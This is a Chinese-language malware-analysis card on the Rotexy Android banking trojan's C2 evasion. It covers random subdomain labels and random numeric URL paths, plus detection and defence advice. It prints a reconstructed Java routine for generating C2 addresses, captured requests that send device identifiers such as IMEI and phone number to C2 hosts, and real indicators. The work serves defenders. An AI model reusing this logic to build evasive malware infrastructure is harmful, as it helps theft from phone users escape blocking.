---
id: mobile-android-rotexy-c2-dynamic-subdomain-random-path
title: Rotexy 银行木马动态 C2 子域名与随机路径：每次请求在 host 前插入 5-7 位随机字母子域标签并追加区间随机数字，规避域名封禁
type: scenario
domain: mobile
path: mobile/android
technique: rotexy-c2-dynamic-subdomain-random-number-path
tags:
- android
- malware
- banker
- rotexy
- c2
- dga
- subdomain
- evasion
- apk
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1395
  verified_at: '2026-12-19T20:53:47+08:00'
  notes: 已对照原文与图 03/04/05/19/20 核对：Plugs 各版本 api_url/api_panel_url、getApiUrl 的随机数字与 DynamicSubDomain 随机 5-7 位子域标签算法、日志串、两次 POST 的 Host 子域不同均一致；dedup top 候选均 related 非同一链；无受影响版本。
url: /docs/mobile/android/mobile-android-rotexy-c2-dynamic-subdomain-random-path/
draft: false
kb_aliases:
- Rotexy 动态 C2
- DynamicSubDomain
- getApiUrl
- api_url_dynamic
- 动态底层域名
- 随机子域名 C2
- 伪随机 URL 路径
---

## 一句话结论

Rotexy 银行木马每次向 C2 发请求前都调用 `Plugs.getApiUrl()` 现算地址：先取 `api_url`（或 `api_panel_url`）基址并拼接一个 `[min, max)` 区间的随机数字，当 `DynamicSubDomain` 开启时再按 `://` 拆分，在主机名前插入 5-7 位由 `qwertyuiopasdfghjklzxcvbnm` 随机打乱截取的子域标签，使每次请求落到随机子域名（抓包中同族两次请求的 Host 分别为 `vfrx5263.ajax1.googleapis.link` 与 `vzlx67432.ajax1.googleapis.link`）或随机数字路径（`/[number]`，0-9999），让按域名的封禁与 sinkhole 失效。

## 原理

- **可配置基址**：`Plugs` 构造函数里硬编码 `api_url`（如早期样本 `http://s4.apps.darkclub.net/request/`、`http://ajax2.googleapis.link/request/`）或 2018 样本的 `api_panel_url = "http://81.177.135.30/"`；`getApiUrl()` 先用 `getPrivateData("api_url")` 读本地偏好，为空才回落到 `api_panel_url`——即 C2 可通过 `URL` 命令改写基线地址。
- **随机数字**：`v10 = v9.concat(Integer.toString(new Random().nextInt(api_url_dynamic_max_range - api_url_dynamic_min_range) + api_url_dynamic_min_range))`。2018 样本区间为 1-9999（连 IP 基址也每次拼成不同 URL）；早期动态子域样本的区间字段为 3-6，并另配置 `api_url_dynamic_str = "qwertyuiopasdfghjklzxcvbnm"`、`api_url_dynamic_int = "123456789"` 两组字符集。
- **随机子域标签（DynamicSubDomain）**：当 `Plugs.DynamicSubDomain` 为 true 时，`String[] v11 = v10.split("://")`，把 `shuffle(shuffle_characters).substring(0, nextInt(shuffle_characters_max_range - shuffle_characters_min_range) + shuffle_characters_min_range)` 插到 `v11[0] + "://"` 与 `"." + v11[1]` 之间——即把 `http://<host>` 变成 `http://<随机 5-7 位标签>.<host>`；`shuffle_characters = "qwertyuiopasdfghjklzxcvbnm"`，截取长度同样是 `[5, 7)` 随机。
- **日志可作检测串**：`Plugs.getApiUrl` 的两条俄语日志分别为 `Создан уникальный адрес без DynamicSubDomain: ` 与 `Создан уникальный адрес с DynamicSubDomain: `；2018 样本中 `Plugs.DynamicSubDomain=false`，只打印“无 DynamicSubDomain 的唯一地址”，即仅随机数字不加子域。
- **每请求换域**：正文说明“对于后续每个请求，恶意软件都会生成一个新的子域名。生成最底层域名的算法已经事先硬编码到木马的代码中”，图 04/图 05 的 patterns 与 register 两次 POST 的 Host 子域标签（`vfrx5263` 与 `vzlx67432`）不同，可印证每次调用重新生成。
- **随机路径**：自 2015-2016 版起，数据以 POST 发到相对地址 `/[number]`，数字伪随机 0-9999；2018 版继续用“随机数字拼在基址后”（如 `http://81.177.135.30/<随机数>`），“一次性”域名则由随机字符串和数字组成，TLD 取 `.cf`/`.ga`/`.gq`/`.ml`/`.tk`。
- **为什么成立**：攻击者把 `*.<base>` 配成泛解析（或批量注册一次性域名）指向同一后端，同一主域下每天可生成海量不同 Host；基于精确域名的黑名单、按域名的 sinkhole 与单域名封禁都会失效，只能按可注册主域 / 泛解析 / ASN / 行为聚类处置。样本配置还有 `repeat = 60`（请求间隔秒数）与 `gcm`/`CryptDelimiter` 字段。

## 触发条件

- 样本 `Plugs` 配置中 `api_url`/`api_panel_url` 存在，`api_url_dynamic_min_range`/`max_range` 非空；每次调用 `getApiUrl()` 发起注册、拉模板或上传数据时重新生成地址。
- 攻击者侧：`*.<base>` 泛解析或一次性域名解析到后端；设备联网且 DNS 可解析。
- 分析侧：拿到 APK 可反编译到 `Plugs`、`getApiUrl` 与静态字段；抓包可见同一主域下 Host 子域随机变化（事务 1 为 `<随机>.<base>`，事务 2 子域不同）。
- 边界：若 `DynamicSubDomain=false` 且基址不带通配/路径规则，则只靠随机数字路径绕过路径类规则，防不住按 IP/主机的封禁；C2 用固定 IP 时子域随机化不生效。

## 利用步骤

（按样本行为还原，非攻击复现）

1. `Plugs` 构造时读入 `api_url`/`api_panel_url`、`api_url_dynamic_min_range`/`max_range`、`shuffle_characters` 与 `DynamicSubDomain` 标志；`repeat`（60）控制轮询间隔。
2. 每次发 C2 请求前：`getPrivateData("api_url")` 为空则用 `api_panel_url`；基址拼一个 `[min,max)` 随机数字。
3. `DynamicSubDomain` 为 true 时 `split("://")`，在 host 前插入随机 5-7 位字母子域标签（`shuffle("qwertyuiopasdfghjklzxcvbnm")` 取前缀），得到 `http(s)://<label>.<host>/...`；否则只用随机数字地址。
4. HTTP 客户端按 `POST /request/register`（设备信息）、`POST /request/patterns`（取短信模板）等相对路径发请求——主机与路径数字每次请求都变，但基址主域不变。
5. 防守侧抓包按“主域 + 随机子域/随机数字路径”模式识别：`vfrx5263.ajax1.googleapis.link/POST patterns`、`vzlx67432.ajax1.googleapis.link/POST register` 等。

## PoC

按原文代码截图重写的最小示意（占位基址，未执行）：

```java
// Plugs 配置字段（节选）
this.api_url = "http://<base>/request/";
this.api_url_dynamic_min_range = 1;
this.api_url_dynamic_max_range = 9999;
this.shuffle_characters = "qwertyuiopasdfghjklzxcvbnm";
this.shuffle_characters_min_range = 5;
this.shuffle_characters_max_range = 7;

public String getApiUrl() {
    String v9 = getPrivateData("api_url");
    if (v9 == null) v9 = this.api_panel_url;
    Random r = new Random();
    String v10 = v9 + (r.nextInt(api_url_dynamic_max_range - api_url_dynamic_min_range) + api_url_dynamic_min_range);
    if (Plugs.DynamicSubDomain) {
        String[] v11 = v10.split("://");
        String label = shuffle(shuffle_characters)
                .substring(0, r.nextInt(shuffle_characters_max_range - shuffle_characters_min_range) + shuffle_characters_min_range);
        v10 = v11[0] + "://" + label + "." + v11[1];
    }
    return v10;
}
```

```text
# 抓包特征（同族样本）：
POST /request/patterns HTTP/1.1   Host: vfrx5263.ajax1.googleapis.link   {"imei":"<15位>"}
POST /request/register HTTP/1.1   Host: vzlx67432.ajax1.googleapis.link  {"model":...,"phone":...,"operator":...,"version":...,"country":...,"imei":...}
```

## 变体与关联

- 同族其他卡：[[mobile-android-rotexy-c2-sms-patterns-autoreply-delete]]（同一次 `register` 响应的 patterns 模板）、[[mobile-android-rotexy-command-map-gcm-c2-sms]]（`URL` 命令可改写 `api_url`）。
- 其他平台 DGA：[[code-analysis-reverse-windows-grandoreiro-multiseed-dga-doh-port-mapping]]、[[code-analysis-reverse-windows-sunburst-dga-dns-cname-http-c2]]（Windows 系按日期/种子算法生成域名，不同于本卡的“随机数字后缀 + 随机子域标签”）。
- 变体：以 IP 为基址并追加随机数字路径（2018 样本 `api_panel_url = http://81.177.135.30/` + `1-9999` 随机数）；一次性域名（随机字符串+数字，`.cf/.ga/.gq/.ml/.tk`）；早期版本用 `api_url_dynamic_str`/`api_url_dynamic_int` 字符集与 3-6 区间拼标签；C2 地址可经 `URL` 命令或短信 `393838` 口令改写。
- 边界：固定单域或 IP 直连时随机化失效；泛解析仍会暴露主域注册信息与证书/SNI 特征；DNS 大规模 NXDOMAIN 与“同主域海量随机子域”日志可聚类。

## 检测与防御

- 检测：DNS/代理日志中同一主域出现大量随机标签子域（`<label>.<base>`），或同一 IP/主域下 URL 末段为 0-9999 随机数字；`Plugs` 类中的字符串 `DynamicSubDomain`、`api_url_dynamic`、`shuffle_characters`、俄语日志 `Создан уникальный адрес с DynamicSubDomain`；Host 的 ASN/证书与已知恶意主域一致即拦截。
- 防御：按可注册主域与通配符整体阻断而非按单个 Host；sinkhole 需泛解析；对“主域泛解析 + 同证书 + 短时间内多子域”做行为告警；移动端 EDR 检测网络连接中主域与随机子域组合。
- 响应：提取 `api_url`/`api_panel_url`、`gcm`、`CryptDelimiter` 字段做 IOC；按主域和注册商信息做下线申请。
